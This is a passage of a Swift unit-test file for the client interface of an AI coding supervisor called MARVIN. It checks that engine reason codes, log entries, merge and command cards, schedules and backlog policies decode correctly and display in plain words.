            out[f.lastPathComponent, default: ""] += code.split(separator: "\n", omittingEmptySubsequences: false)
                .filter { !$0.drop { $0 == " " }.hasPrefix("//") }.joined(separator: "\n")
        }
        return out
    }()

    static func matches(_ pattern: String, in text: String) -> [(groups: [String], end: String.Index)] {
        let r = try! NSRegularExpression(pattern: pattern)
        return r.matches(in: text, range: NSRange(text.startIndex..., in: text)).map { m in
            ((0..<m.numberOfRanges).map { Range(m.range(at: $0), in: text).map { String(text[$0]) } ?? "" }, Range(m.range, in: text)!.upperBound)
        }
    }
    static func all(_ pattern: String) -> Set<String> { Set(files.values.flatMap { matches(pattern, in: $0).map { $0.groups[1] } }) }

    /// The parts between commas of the bracket that `start` stands before.
    static func arguments(_ text: String, from start: String.Index) -> [String] {
        var out: [String] = [], part = "", depth = 0, quoted = false, i = start
        while i < text.endIndex {
            let ch = text[i]
            if quoted {
                part.append(ch)
                if ch == "\\" { i = text.index(after: i); if i < text.endIndex { part.append(text[i]) } } else if ch == "\"" { quoted = false }
            } else if ch == "\"" { quoted = true; part.append(ch) }
            else if "([{".contains(ch) { depth += 1; if depth > 1 { part.append(ch) } }
            else if ")]}".contains(ch) {
                depth -= 1
                if depth == 0 { out.append(part); return out }
                part.append(ch)
            } else if ch == ",", depth == 1 { out.append(part); part = "" } else { part.append(ch) }
            i = text.index(after: i)
        }
        return out
    }

    /// Where a function takes the code: `refuse(code: &str, …)` is `refuse`, 0. A closure with a name counts in its file alone.
    static func takers(_ texts: [String], closures: Bool) -> [String: Set<Int>] {
        var out: [String: Set<Int>] = [:]
        func note(_ name: String, _ params: [String]) {
            let own = params.map { $0.trimmingCharacters(in: .whitespacesAndNewlines) }.filter { $0.range(of: #"^(&('\w+ )?)?(mut )?self\b"#, options: .regularExpression) == nil }
            for (i, p) in own.enumerated() where p.range(of: #"^(reason_)?code\b"#, options: .regularExpression) != nil { out[name, default: []].insert(i) }
        }
        for text in texts {
            for m in matches(#"\bfn (\w+)(?:<[^>]*>)?\s*(?=\()"#, in: text) where !closures { note(m.groups[1], arguments(text, from: m.end)) }
            for m in matches(#"let (\w+) = \|([^|]*)\|"#, in: text) where closures { note(m.groups[1], m.groups[2].components(separatedBy: ",")) }
        }
        return out
    }

    /// The literals of a part that chooses one: `if some { "named" } else { "not-named" }`, but not the key of `row["id"]`.
    private static func literals(_ part: String) -> [String] {
        guard !part.contains("=>") else { return [] }
        return matches(#"(?<!\[)"([a-z][a-z0-9-]*)""#, in: part).map { $0.groups[1] }
    }

    static func given(to names: (String) -> Bool) -> Set<String> {
        var out = Set<String>()
        let functions = takers(Array(files.values), closures: false)
        for text in files.values {
            let own = takers([text], closures: true)
            for m in matches(#"(?<!fn )\b(\w+)\s*(?=\()"#, in: text) where names(m.groups[1]) {
                let args = arguments(text, from: m.end)
                for i in own[m.groups[1]] ?? functions[m.groups[1]] ?? [] where i < args.count { out.formUnion(literals(args[i])) }
            }
        }
        return out
    }

    /// Why something waits, was refused, held or decided.
    static let reasons: Set<String> = {
        var out = given { $0 != "why" }
        for text in files.values {
            // "reasonCode": …, and the pair a refusal is made of: Err(("late", …)).
            for m in matches(#""(?:reasonCode|code)":\s*(?=[^\s])"#, in: text) {
                out.formUnion(literals(arguments("(" + text[m.end...].prefix(400) + ")", from: "(".startIndex).first ?? ""))
            }
        }
        out.formUnion(all(#"(?:Err\(|=> |\| )\(\s*"([a-z][a-z0-9-]*)","#))
        out.formUnion(all(#"Some\(\(\s*"([a-z][a-z0-9-]*)",\s*why"#))
        out.formUnion(all(#"const \w*CODE: &str = "([a-z-]+)""#))
        // These say what was decided or how it stands, not why.
        return out.subtracting(["act", "refuse", "on"])
    }()
}

runner.suite("supervisor-labels") {
    runner.test("every code in the engine's source has words of its own") {
        func check(_ codes: Set<String>, _ words: [String: String], atLeast: Int, _ what: String) {
            runner.expect(codes.count >= atLeast, "\(what): the source was read, \(codes.count) codes")
            runner.expect(codes.subtracting(words.keys).sorted(), equals: [], "\(what) without words")
        }
        let L = SupervisorLabels.self
        check(EngineSource.reasons, L.refusals, atLeast: 140, "reasons")
        check(EngineSource.given { $0 == "why" }, L.misses, atLeast: 20, "what a mandate did not cover")
        check(EngineSource.all(#"(?:Ref::(?:new|reason)\(\s*|trigger: )"([a-z-]+)""#), L.wakes, atLeast: 10, "reasons of a wake")
        let cards = EngineSource.all(#"queue = json!\(\{\s*"kind": "([a-z-]+)""#).union(EngineSource.all(#"\n\s*json!\(\{"kind": "([a-z-]+)", "(?:command|entries)""#))
        check(cards, Dictionary(uniqueKeysWithValues: cards.compactMap { c in L.card(kind: "queue", queueKind: c).map { (c, $0) } }), atLeast: 9, "cards")
        check(EngineSource.all(#""((?:mandate|grant|command|decided|queue|pull|merge|machine|follow)\.[a-z-]+)""#)
                .filter { !["json", "jsonl", "lock"].contains($0.components(separatedBy: ".")[1]) }
                .union(EngineSource.all(#""verb": "([a-zA-Z._-]+)""#).subtracting(L.verbs.keys)),
              L.events, atLeast: 50, "lines of the log")
        let tools = (try? String(contentsOf: EngineSource.root.appendingPathComponent("rust/supervisor/src/supervise_tools.json"), encoding: .utf8)) ?? ""
        check(Set(EngineSource.matches(#"(?m)^  "name": "([a-z_]+)""#, in: tools).map { $0.groups[1] }), L.verbs, atLeast: 20, "what it can do")
        for stage in EngineSource.all(#""stage"\]? ?[:=] ?"([a-z]+)""#).subtracting(["off", "live"]) {
            // An unknown one has its reason instead of a name.
            runner.expect(SupervisorPull.Row(slug: "a", stage: stage, why: "x").outcome != "X", "backlog: \(stage)")
        }
        for state in ["time-limit", "emergency-stop", "withdrawn", "off", "engine", "cut-off", "not-started"] {
            runner.expect(SupervisorCommandRun(id: "r", name: "a", at: nil, state: state, detail: "x").outcome != "X", "a command: \(state)")
        }
    }
    runner.test("a code of a newer engine is said in the engine's own words") {
        runner.expect(SupervisorLabels.refusal("machine") ?? "", equals: "Mac at its limit", "a known one has a short name")
        runner.expect(SupervisorLabels.refusal("moon-rose") == nil, "an unknown one has none")
        runner.expect(SupervisorLabels.why("moon-rose", "the moon is up") ?? "", equals: "The moon is up", "its reason says it")
        runner.expect(SupervisorLabels.why("moon-rose", nil) ?? "", equals: "Moon rose", "without one, at least words")
        runner.expect(SupervisorLabels.why("late", " ") ?? "", equals: "Too late", "a known one without a sentence")
        runner.expect(SupervisorLabels.why(nil, nil) == nil, "nothing to say")
        runner.expect(SupervisorLabels.why("machine", "the Mac is at its limit: 38 % of the memory is free, the limit is 45 %") ?? "",
                      equals: "The Mac is at its limit: 38 % of the memory is free, the limit is 45 %. It goes on by itself as soon as your limits allow it.", "what waits for the Mac")
        runner.expect(SupervisorLabels.why("conflict-script", "the conflict script tools/a.sh was put aside: it changed b.txt, which it does not list") ?? "",
                      equals: "The conflict script tools/a.sh was put aside: it changed b.txt, which it does not list. It is not run again until you approve it again.", "a script put aside")
        runner.expect(SupervisorLabels.why("machine", "the Mac is at its limit", over: true) ?? "", equals: "The Mac is at its limit", "a start that was left out does not go on")
        let strip = SupervisorStrip.make(status: supStatus(run: "paused", pause: .init(reason: "moon-rose", detail: "the moon is up")), feedConnected: true, tokenError: nil, now: supNow, timeZone: supUTC)
        runner.expect([strip.modeLabel, strip.detail], equals: ["Paused", "The moon is up"], "a pause for a new reason")
        runner.expect(SupervisorStrip.announcement(from: .shadow, to: .pausedByFault("moon-rose")) ?? "", equals: "Supervisor paused", "and it is not called a failure")
        runner.expect(SupervisorCommandRun(id: "r", name: "a", at: nil, state: "moon-rose", detail: "the moon is up").outcome, equals: "The moon is up", "a command")
        runner.expect(SupervisorPull.Row(slug: "a", stage: "moon-rose", why: "the moon is up").outcome, equals: "The moon is up", "a backlog item")
    }
    runner.test("the reasons of a wake make one sentence") {
        runner.expect(SupervisorLabels.wakes(["question", "job-ended", "message"]) ?? "", equals: "A tab asked a question, a background job ended, you wrote to it", "in the order they came")
        runner.expect(SupervisorLabels.wakes([]) == nil, "none known")
        runner.expect(SupervisorLabels.wakes(["idle"]) ?? "", equals: "A tab stopped before its plan was finished", "a tab that stands still")
    }
    runner.test("every code of the engine has words, and none of them is a code") {
        let all = [SupervisorLabels.wakes, SupervisorLabels.verbs, SupervisorLabels.events, SupervisorLabels.cards, SupervisorLabels.refusals,
                   SupervisorLabels.categories, SupervisorLabels.misses]
        for table in all {
            for (code, label) in table {
                runner.expect(!label.contains("_") && !label.contains(".") && label.first?.isUppercase == true, "\(code): \(label)")
            }
        }
    }
    runner.test("each switch says what it lets the supervisor do") {
        for c in SupervisorStatus.categories {
            runner.expect(SupervisorSwitch.title(c) != SupervisorLabels.readable(c) && !SupervisorSwitch.what(c).contains("not known"), c)
        }
        runner.expect(SupervisorSwitch.title("moon_rose"), equals: "Moon rose", "a new one")
    }
    runner.test("an unknown code reads as words") {
        runner.expect(SupervisorLabels.readable("merge.new-thing"), equals: "Merge: new thing", "namespace")
        runner.expect(SupervisorLabels.readable("wakeNow"), equals: "Wake now", "camel case")
        runner.expect(SupervisorLabels.readable("propose_queue"), equals: "Propose queue", "underscore")
        runner.expect(SupervisorLabels.readable(""), equals: "Unknown", "nothing")
        runner.expect(SupervisorLabels.wake("moon-rose"), equals: "Moon rose", "a new wake reason")
        runner.expect(SupervisorLabels.card(kind: "queue", queueKind: "moon-rose") == nil, "a new card keeps the engine's title")
        runner.expect(SupervisorLabels.card(kind: "question") == nil, "a card the engine titles itself")
        runner.expect(SupervisorLabels.card(kind: "scope", act: "close_session") ?? "", equals: "Close this tab?", "closing a tab is no plan")
        runner.expect(SupervisorLabels.card(kind: "scope") == nil, "a scope card that says neither")
    }
    runner.test("who wrote the line decides between two meanings") {
        runner.expect(SupervisorLabels.verb("start", actor: "runtime", kind: "wake"), equals: "Woke up", "a wake")
        runner.expect(SupervisorLabels.verb("end", actor: "runtime", kind: "wake"), equals: "Went back to sleep", "its end")
        runner.expect(SupervisorLabels.verb("confirm", actor: "external"), equals: "Answer to a permission card", "another program does what the supervisor can do")
        runner.expect(SupervisorLabels.verb("start", actor: "user"), equals: "Started", "the supervisor")
        runner.expect(SupervisorLabels.verb("message", actor: "user"), equals: "You wrote to it", "a message")
        runner.expect(SupervisorLabels.verb("inbox.consent", actor: "user"), equals: "Your click on a card", "a click")
        runner.expect(SupervisorLabels.verb(""), equals: "Record", "a line without a verb")
        runner.expect(SupervisorLabels.decision("refuse") ?? "", equals: "Refused", "refused")
        runner.expect(SupervisorLabels.decision("act") == nil, "done needs no word")
    }
}

runner.suite("supervisor-tolerance") {
    runner.test("a card of a new kind neither breaks the inbox nor loses its terms") {
        let json = #"{"items":[{"id":"a","revision":1,"createdAt":"2026-10-30T13:00:00Z","sessionId":null,"kind":"queue","escalatedBecause":{"code":"human-only","label":"Yours"},"grounds":[],"actions":[],"state":"open","queue":{"kind":"mandate","proposal":{"category":"questions","mode":"shadow","perDay":20},"label":"Tab questions","text":["It may answer.","Shadow."],"replaces":{"id":"m0","perDay":5},"askedBy":"supervisor"}},{"id":"broken"},{"id":"b","revision":1,"createdAt":"2026-10-30T13:00:00Z","sessionId":"s1","kind":"question","escalatedBecause":{"code":"x","label":"Y"},"grounds":[],"actions":[],"state":"open"}]}"#
        let items = SupervisorInboxItem.decodeList(Data(json.utf8)) ?? []
        runner.expect(items.map(\.id), equals: ["a", "broken", "b"], "both readable cards, and the broken one")
        runner.expect(items.map(\.isBroken), equals: [false, true, false], "which says so")
        let q = items.first?.queue
        runner.expect(q?.text ?? [], equals: ["It may answer.", "Shadow."], "what it gives")
        runner.expect(q?.askedBy ?? "", equals: "supervisor", "who asked")
        runner.expect(q?.terms["perDay"].whole, equals: 20, "the terms")
        runner.expect(q?.replacedTerms["perDay"].whole, equals: 5, "what it replaces")
        runner.expect(q?.proposal == nil, "it is no merge")
    }
    runner.test("a merge card still decodes as one") {
        let json = #"{"kind":"merge","proposal":{"target":"main-dev","gate":"make test","timeoutMs":60000,"holds":[],"validForHours":24,"timeZone":"UTC"},"replaces":{"target":"old","gate":"g"}}"#
        let q = try? JSONDecoder().decode(SupervisorQueueCard.self, from: Data(json.utf8))
        runner.expect(q?.proposal?.target ?? "", equals: "main-dev", "typed")
        runner.expect(q?.replaces?.target ?? "", equals: "old", "replaces")
    }
    runner.test("a log line without a reason text or a verb keeps the log") {
        let json = #"{"entries":[{"seq":3,"at":"2026-10-30T13:00:00Z","actor":"runtime","verb":null,"reason":{"code":"unspecified"},"grounds":[]},{"seq":2,"at":"2026-10-30T12:00:00Z","actor":"user","verb":"cap","reason":{"code":"user","text":"10"},"grounds":[]},{"at":"no seq"}],"hasMore":false,"nextBefore":null,"todayCount":2}"#
        let page = try? JSONDecoder().decode(SupervisorLedgerPage.self, from: Data(json.utf8))
        runner.expect(page?.entries.map(\.seq) ?? [], equals: [3, 2], "both lines")
        runner.expect(page?.todayCount, equals: 2, "count")
    }
    runner.test("a log line says who did it, why it woke and under what") {
        let json = #"{"entries":[{"seq":5,"at":"x","actor":"external","kind":"control","verb":"confirm","sessionId":"s1","tabTitle":"Fix login","reason":{"code":"program","text":"asked"},"grounds":[]},{"seq":4,"at":"x","actor":"runtime","kind":"control","verb":"merge.merged","reason":{"code":"merged","text":"done"},"grounds":[]},{"seq":3,"at":"x","actor":"runtime","kind":"wake","wakeId":"w","verb":"start","triggers":["question","job-ended"],"reason":{"code":"unspecified"},"grounds":[]},{"seq":2,"at":"x","actor":"supervisor","kind":"verb","wakeId":"w","verb":"answer","sessionId":"s1","tabTitle":"Fix login","mandateId":"m1","grantId":null,"category":"questions","reason":{"code":"mandate"},"argSummary":"Which store?","grounds":[]},{"seq":1,"at":"x","actor":"user","kind":"message","verb":"message","reason":{"code":"user-message","text":"hello"},"grounds":[]}],"hasMore":false,"todayCount":5}"#
        let e = (try? JSONDecoder().decode(SupervisorLedgerPage.self, from: Data(json.utf8)))?.entries ?? []
        guard e.count == 5 else { runner.expect(false, "five lines, not \(e.count)"); return }
        runner.expect(e.map(\.title), equals: ["Answer to a permission card", "Merged", "Woke up", "Answer to a tab", "You wrote to it"], "what")
        runner.expect(e.map { $0.beside { _ in nil } }, equals: ["by another program · Fix login", "by MARVIN", "", "Fix login", ""], "who, where it does not go without saying")
        runner.expect(e.map(\.why), equals: ["Asked", "Done", "A tab asked a question, a background job ended", "Which store?", "Hello"], "why")
        runner.expect(e.map { $0.under ?? "-" }, equals: ["-", "-", "-", "Under your mandate “Tab questions”", "-"], "the mandate")
        let grant = SupervisorLedgerEntry(seq: 9, at: "x", verb: "confirm", grantId: "g1")
        runner.expect(grant.under ?? "", equals: "You allowed it once", "a one-time permission")
        runner.expect(SupervisorLedgerEntry(seq: 9, at: "x", actor: "user", verb: "mandate.given", mandateId: "m1", category: "plans").under ?? "", equals: "The mandate “Plans”", "the line of the mandate itself")
        runner.expect(SupervisorLedgerGlyph.for(decision: "act", actor: "external"), equals: "app.connected.to.app.below.fill", "a mark of its own")
    }
    runner.test("why a page has no answer") {
        runner.expect(SupervisorProblem.of(status: 405, message: "HTTP 405"), equals: .tooOld, "the route is not there")
        runner.expect(SupervisorProblem.of(status: 404, message: "MARVIN has nothing at /api/x.", code: "no-such-address"), equals: .tooOld, "nor is the address")
        runner.expect(SupervisorProblem.of(status: 404, message: "HTTP 404"), equals: .tooOld, "nor known")
        runner.expect(SupervisorProblem.of(status: 404, message: "unknown project"), equals: .refused("unknown project"), "a reason is shown")
    }
    runner.test("the newer feed events name the page to read again") {
        for (name, page) in [("supervisor.mandates", SupervisorPage.rights), ("supervisor.grants", .rights), ("supervisor.commands", .commands),
                             ("supervisor.machine", .machine), ("supervisor.notes", .notes), ("supervisor.report", .report)] {
            runner.expect(SupervisorFeedEvent.decode(name: name, data: Data(#"{"projectId":"p"}"#.utf8)), equals: .page(page), name)
        }
        runner.expect(SupervisorFeedEvent.decode(name: "supervisor.reminder", data: Data(#"{"projectId":"p","text":"Two cards wait","items":[]}"#.utf8)),
                      equals: .reminder(text: "Two cards wait"), "a reminder is a sentence")
        runner.expect(SupervisorFeedEvent.decode(name: "supervisor.moon", data: Data("{}".utf8)) == nil, "an unknown event is ignored")
    }
}

runner.suite("supervisor-work") {
    func branch(_ name: String, _ status: String, _ target: String?) -> SupervisorMergeView.Branch {
        SupervisorMergeView.Branch(branch: name, status: status, code: "x", reason: "r", at: "x", prediction: nil, gateExit: nil,
                                   commit: nil, report: nil, reported: nil, tab: nil, target: target)
    }
    runner.test("a reason of the engine starts as a sentence, a name keeps its letters") {
        for (from, to) in [("the plan is not approved yet", "The plan is not approved yet"), ("Free memory is low.", "Free memory is low."), ("", ""),
                           ("release/2.4 fails its own test", "release/2.4 fails its own test"), ("services/ledger/Makefile has changed", "services/ledger/Makefile has changed"),
                           ("disk-ok ended with an error", "disk-ok ended with an error"), ("3 tabs work already", "3 tabs work already")] {
            runner.expect(from.capitalizedStart, equals: to, "“\(from)”")
        }
    }
    runner.test("commands: who starts them, how a run ended, what was missed") {
        let c = SupervisorCommands.read(Data(#"{"commands":[{"id":"c1","name":"nightly","command":"make demo-check","folder":".","limitSeconds":600,"startedBy":["supervisor"],"times":[{"at":"08:00","days":[1,2,3,4,5]},{"every":120},{"moon":1}],"events":["branch-merged","failed:build"],"late":"once","perDay":4,"overlap":false,"pins":{"/w/Makefile":"d"},"state":"changed","why":"a file has changed","last":{"run":"r1","commandId":"c1","name":"nightly","by":"time","at":"2026-10-30T08:00:00Z","state":"ended","ok":false,"exitCode":2}}],"runs":[{"run":"r2","name":"nightly","by":"user","at":"2026-10-30T13:00:00Z","state":"running"}],"missed":[{"due":"d1","name":"nightly","dueAt":"2026-10-29T08:00:00Z","cause":"at 08:00","code":"late","why":"it could not start in time"}],"waiting":[],"suggestions":{"commands":[{"name":"x","command":"make x","folder":"","why":"y"}],"error":null},"maxSeconds":14400,"maxPerDay":500,"maxText":2000}"#.utf8))
        runner.expect(c?.commands.first?.starters ?? "", equals: "You · the supervisor · Mon–Fri at 08:00 · every 2 h · after a merge · after build failed", "starters")
        runner.expect(c?.commands.first?.last?.outcome ?? "", equals: "Failed (exit 2)", "outcome")
        runner.expect(c?.summary ?? "", equals: "nightly runs", "a run in flight first")
        runner.expect(c?.missed.first?.at ?? "", equals: "2026-10-29T08:00:00Z", "when it was due")
        runner.expect(c?.suggestions.first?.command ?? "", equals: "make x", "suggestions")
        runner.expect(SupervisorCommandRun(id: "r", name: "n", at: nil, state: "moon-rose").outcome, equals: "Moon rose", "an unknown end")
        runner.expect(SupervisorCommand(supJSON(#"{"name":"n","command":"make a","folder":"."}"#))?.id ?? "", equals: "n", "a card's proposal has no id")
    }
    runner.test("a schedule in words, and as the engine takes it") {
        runner.expect(SupervisorSchedule.every(minutes: 60).words, equals: "Every hour", "hour")
        runner.expect(SupervisorSchedule.every(minutes: 90).words, equals: "Every 90 min", "minutes")
        runner.expect(SupervisorSchedule.at("08:00", days: []).words, equals: "Daily at 08:00", "daily")
        runner.expect(SupervisorSchedule.at("08:00", days: [4, 1]).words, equals: "Mon, Thu at 08:00", "some days")
        runner.expect((SupervisorSchedule.at("08:00", days: [1, 2, 3, 4, 5, 6, 7]).body["days"]) == nil, "every day is no list")
        runner.expect(SupervisorSchedule.clock("8:05") ?? "", equals: "08:05", "two digits")
        runner.expect(SupervisorSchedule.clock("24:00") == nil && SupervisorSchedule.clock("8") == nil && SupervisorSchedule.clock("08:5") == nil, "not a time")
    }
    runner.test("the backlog pull: stage, marks, and that only up asks") {
        let p = SupervisorPull.read(Data(#"{"stage":"shadow","error":null,"policy":{"enabled":true},"digest":"d","perDay":3,"opensInMinutes":0,"today":1,"marks":{"fix-a":{"by":"user","at":"2026-10-30T10:00:00Z","needs":[],"tags":[],"reason":null},"fix-b":{"by":"supervisor","at":"2026-10-30T11:00:00Z"}},"waiting":{"code":"per-day","reason":"3 of 3 today","at":"x"},"pulls":[{"slug":"fix-a","session":"s1","stage":"opened","at":"2026-10-30T12:00:00Z"}]}"#.utf8))
        runner.expect(p?.summary ?? "", equals: "In shadow · 1 of 3 today", "summary")
        runner.expect(p?.marks.map(\.slug) ?? [], equals: ["fix-b", "fix-a"], "newest mark first")
        runner.expect(p?.waitingReason ?? "", equals: "3 of 3 today", "why it waits")
        runner.expect(SupervisorPull.widens(from: "shadow", to: "on"), "up")
        runner.expect(!SupervisorPull.widens(from: "on", to: "off"), "down")
        runner.expect(SupervisorPull.read(Data(#"{"stage":"off","error":"changed"}"#.utf8))?.summary ?? "", equals: "Off · needs you", "a policy that changed")
    }
    runner.test("places for working tabs") {
        let json = #"{"cap":4,"effectiveCap":4,"entries":[{"broken":true}],"places":{"limit":3,"kinds":{"tests":1,"docs":2},"working":3,"waiting":["s4"],"waitingSince":[{"sessionId":"s4","since":"2026-10-30T13:48:00Z"}]}}"#
        let q = SupervisorQueueView.decode(Data(json.utf8))
        runner.expect(q?.places?.waited("s4", now: supNow) ?? "", equals: "for 12 min", "how long a tab waits")
        runner.expect(q?.places?.waited("s5", now: supNow) == nil, "not known of another")
        runner.expect(q?.places?.line ?? "", equals: "3 of 3 places taken · 1 in line", "line")
        runner.expect(q?.places?.kinds.map(\.name) ?? [], equals: ["docs", "tests"], "kinds by name")
        runner.expect(q?.entries.count ?? -1, equals: 0, "an unreadable entry is skipped")
        runner.expect(SupervisorTabPlaces.widens(from: 3, to: nil), "no limit is wider")
        runner.expect(SupervisorTabPlaces.widens(from: 3, to: 4), "more")
        runner.expect(!SupervisorTabPlaces.widens(from: nil, to: 4), "a first limit narrows")
        runner.expect(SupervisorTabPlaces.workingBody(projectId: "p", limit: nil)["limit"] is NSNull, "none is null")
    }
    runner.test("merge: several targets, or the one of an older engine") {
        let many = SupervisorMergeView.decode(Data(#"{"authorisation":{"target":"a","gate":"g"},"authorisations":[{"target":"a","gate":"make a","timeoutSeconds":60,"holds":[],"expired":false,"group":4,"culprit":"make who","scripts":[{"path":"fix.sh","files":["CHANGELOG"],"digest":"d","stopped":{"at":"x","why":"it changed too much"}}],"red":null},{"target":"b","gate":"make b","red":{"commit":"abc","reason":"its own test failed","report":"tail","at":"x"}}],"holds":[],"priority":[{"branch":"tab-x","at":"y"}],"branches":[{"branch":"tab-x","status":"waiting","code":"target-red","reason":"r","at":"x","target":"b"}],"ended":null,"running":null}"#.utf8))
        runner.expect(many?.targets.map(\.target) ?? [], equals: ["a", "b"], "targets")
        runner.expect(many?.targets.first?.group, equals: 4, "group")
        runner.expect(many?.targets.first?.scripts.first?.stopped ?? "", equals: "it changed too much", "a script put aside")
        runner.expect(many?.targets.last?.red?.reason ?? "", equals: "its own test failed", "red")
        runner.expect(many?.priority ?? [], equals: ["tab-x"], "priority")
        runner.expect(many?.branches.first?.target ?? "", equals: "b", "a branch's target")
        let one = SupervisorMergeView.decode(Data(#"{"authorisation":{"target":"a","gate":"g","timeoutSeconds":60,"holds":[],"approvedAt":"x","expiresAt":"y","timeZone":"UTC","expired":false},"holds":[],"branches":[]}"#.utf8))
        runner.expect(one?.targets.map(\.target) ?? [], equals: ["a"], "one target")
    }
    runner.test("notes and first messages") {
        let n = SupervisorNotes(notes: [.init(name: "a", text: "abc")], used: 3, perNote: 5, total: 8, count: 2)
        runner.expect(n.problem(name: "b", text: "123456") ?? "", equals: "A note has 5 characters at most; this one has 6.", "too long")
        runner.expect(n.problem(name: "b", text: "12345") == nil, "fits")
        runner.expect(SupervisorNotes(notes: n.notes, used: 5, perNote: 5, total: 8, count: 2).problem(name: "a", text: "12345") == nil, "its own old text does not count")
        runner.expect(SupervisorNotes(notes: n.notes, used: 3, perNote: 5, total: 8, count: 1).problem(name: "b", text: "x") ?? "", equals: "There are 1 notes already; delete one first.", "full")
        let t = SupervisorTemplates.read(Data(#"{"files":[{"name":"brief","path":"docs/brief.md","kind":"template","digest":"d","approvedAt":"x","problem":"it changed"}],"error":null,"shown":{"path":"docs/brief.md","digest":"e","text":"{{task}}"}}"#.utf8))
        runner.expect(t?.summary ?? "", equals: "1 approved · 1 not used", "summary")
        runner.expect(t?.shown?.digest ?? "", equals: "e", "what an approval would be for")
    }
    runner.test("places: what asks, in which words, and a kind's name") {
        runner.expect(SupervisorTabPlaces.question(from: 3, to: 4), equals: "Let 4 tabs work at the same time instead of 3?", "more")
        runner.expect(SupervisorTabPlaces.question(from: 1, to: nil), equals: "Take away the limit of 1 working tab?", "none")
        runner.expect(SupervisorTabPlaces.question(kind: "tests", from: 1, to: 2), equals: "Let 2 tabs of “tests” work at the same time instead of 1?", "a kind")
        runner.expect(SupervisorTabPlaces.question(kind: "tests", from: 2, to: nil), equals: "Take away the limit of 2 working tabs of “tests”?", "a kind's limit")
        let p = SupervisorTabPlaces(kinds: [.init(name: "tests", limit: 1)])
        runner.expect(p.problem(kind: "docs") == nil, "a name")
        runner.expect(p.problem(kind: " ") ?? "", equals: "Name the kind of work.", "empty")
        runner.expect(p.problem(kind: "two words") ?? "", equals: "A kind has 1 to 40 letters, digits, dots, hyphens or underscores.", "a space")
        runner.expect(p.problem(kind: "tests") ?? "", equals: "“tests” has a limit already.", "twice")
        let full = SupervisorTabPlaces(kinds: (1...20).map { .init(name: "k\($0)", limit: 1) })
        runner.expect(full.problem(kind: "docs") ?? "", equals: "There are 20 kinds already; take one away first.", "full")
        runner.expect(SupervisorQueuePresentation.capWidens(from: 4, to: 5) && !SupervisorQueuePresentation.capWidens(from: 4, to: 3), "open tabs: only more asks")
        runner.expect(SupervisorQueuePresentation.capQuestion(from: 1, to: 2), equals: "Let 2 tabs be open at the same time instead of 1?", "open tabs")
    }
    runner.test("queue: the row says places, an entry its reason in short") {
        let q = SupervisorQueueView.decode(Data(#"{"cap":4,"entries":[{"id":"a","title":"A","briefHead":"b","status":"queued","position":1,"after":[],"wider":[],"approvedAt":"x","expiresAt":"y","kind":"tests","blocked":{"code":"working","reason":"3 tabs work already","at":"z"}},{"id":"b","title":"B","briefHead":"b","status":"queued","position":2,"after":[],"wider":[],"approvedAt":"x","expiresAt":"y","hold":{"reason":"wait for the plan","at":"z"}},{"id":"c","title":"C","briefHead":"b","status":"opened","after":[],"wider":[],"approvedAt":"x","expiresAt":"y","blocked":{"code":"working","reason":"old","at":"z"}}],"places":{"limit":3,"kinds":{},"working":2,"waiting":[]}}"#.utf8))!
        runner.expect(SupervisorQueuePresentation.rowSummary(q), equals: "2 wait · 2 of 3 places taken", "row")
        runner.expect(SupervisorQueuePresentation.rowSummary(SupervisorQueueView(cap: 1)), equals: "Empty", "an older engine")
        runner.expect(q.entries.map { SupervisorQueuePresentation.chip($0) ?? "-" }, equals: ["Limit of working tabs", "Held by the supervisor", "-"], "chips")
    }
    runner.test("the backlog pull: the policy that would hold, and its bodies") {
        let none = SupervisorPull()
        let first = none.proposed("shadow")
        runner.expect(first["enabled"].flag ?? false, "a first policy is on")
        runner.expect(first["stage"].text ?? "", equals: "shadow", "in shadow")
        runner.expect(first["caps"]["perDay"].whole ?? 0, equals: 3, "the engine wants a number a day")
        runner.expect(first["posture"]["permissionStrategy"].text ?? "", equals: "gated", "and how the tabs open")
        let p = SupervisorPull(stage: "shadow", policy: supJSON(#"{"enabled":true,"stage":"shadow","caps":{"perDay":5},"excludeTags":["ui"]}"#))
        runner.expect(p.proposed("on")["caps"]["perDay"].whole ?? 0, equals: 5, "the user's own policy is kept")
        runner.expect(p.proposed("on")["stage"].text ?? "", equals: "on", "only the stage changes")
        let body = SupervisorPull.setBody(projectId: "p", policy: p.proposed("on"))
        let policy = body["policy"] as? [String: Any]
        runner.expect(body["action"] as? String, equals: "set", "set")
        runner.expect((policy?["caps"] as? [String: Any])?["perDay"] as? Int, equals: 5, "numbers stay whole")
        runner.expect(policy?["enabled"] as? Bool, equals: true, "flags stay flags")
        runner.expect(JSONSerialization.isValidJSONObject(body), "it can be sent")
        runner.expect(SupervisorPull.offBody(projectId: "p")["action"] as? String, equals: "off", "off")
        runner.expect(SupervisorPull.readyBody(projectId: "p", slug: "fix-a")["id"] as? String, equals: "fix-a", "ready")
        runner.expect(SupervisorPull.unreadyBody(projectId: "p", slug: "fix-a")["action"] as? String, equals: "unready", "not ready")
    }
    runner.test("the backlog pull: policy, marks and pulls in words") {
        let lines = SupervisorPull.lines(supJSON(#"{"enabled":true,"stage":"on","caps":{"perDay":1,"liveTabs":4,"workingTabs":3},"hours":[{"from":"21:00","to":"07:00"},{"from":"12:00","to":"13:00"}],"excludeTags":["ui","risky"],"releases":{"frozen":["1.4"],"holdTags":["schema"]},"allowBoundaryPaths":true,"needs":{"database":1},"host":{"maxLoad":8},"posture":{"permissionStrategy":"gated"},"delegation":"observe","readyBy":["owner"]}"#))
        runner.expect(lines, equals: [
            "Starts at most 1 tab a day.",
            "Waits while 4 tabs are open or 3 tabs work.",
            "Only between 21:00 and 07:00, and between 12:00 and 13:00.",
            "Leaves out items tagged ui, risky.",
            "Leaves out what is planned for 1.4.",
            "Items tagged schema wait while a release is open.",
            "Takes items that name protected files too.",
            "At most 1 tab at a time uses database.",
            "Waits while this Mac is busy.",
            "Each new tab asks before it changes something.",
            "It only watches these tabs.",
            "Only you mark items ready.",
        ], "known keys")
        runner.expect(SupervisorPull.lines(supJSON(#"{"moon":1}"#)), equals: ["The supervisor may mark items ready too."], "an unknown key is left to the text; the engine's default is said")
        runner.expect(SupervisorPull.lines(.null), equals: [], "no policy, no words")
        runner.expect(SupervisorPull(stage: "shadow", policy: supJSON(#"{"enabled":true,"stage":"on"}"#)).heldInShadow, "the supervisor itself is in shadow")
        runner.expect(!SupervisorPull(stage: "shadow", policy: supJSON(#"{"enabled":true,"stage":"shadow"}"#)).heldInShadow, "the policy says shadow")
        runner.expect(SupervisorPull.Mark(slug: "a", by: "owner").marker, equals: "Marked by you", "owner is you")
